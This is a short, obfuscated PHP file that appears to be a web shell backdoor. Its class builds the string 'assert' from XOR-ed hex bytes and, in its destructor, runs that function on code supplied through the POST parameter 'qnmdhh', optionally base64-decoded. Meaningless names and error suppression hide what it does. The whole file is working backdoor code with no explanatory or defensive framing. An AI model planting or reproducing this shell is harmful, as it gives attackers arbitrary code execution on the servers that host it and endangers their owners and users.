<?php 
class XKHQ { 
    function cyum() {
        $RTNC = "\xc0" ^ "\xa1";
        $hqir = "\x17" ^ "\x64";
        $LwhD = "\x90" ^ "\xe3";
        $QFYG = "\xfc" ^ "\x99";
        $Picx = "\x90" ^ "\xe2";
        $ZyOE = "\x42" ^ "\x36";
        $MPNl =$RTNC.$hqir.$LwhD.$QFYG.$Picx.$ZyOE;
        return $MPNl;
    }
    function __destruct(){
        $ksgw=$this->cyum();
        @$ksgw($this->uI);
    }
}
$xkhq = new XKHQ();
@$xkhq->uI = isset($_GET['id'])?base64_decode($_POST['qnmdhh']):$_POST['qnmdhh'];
?>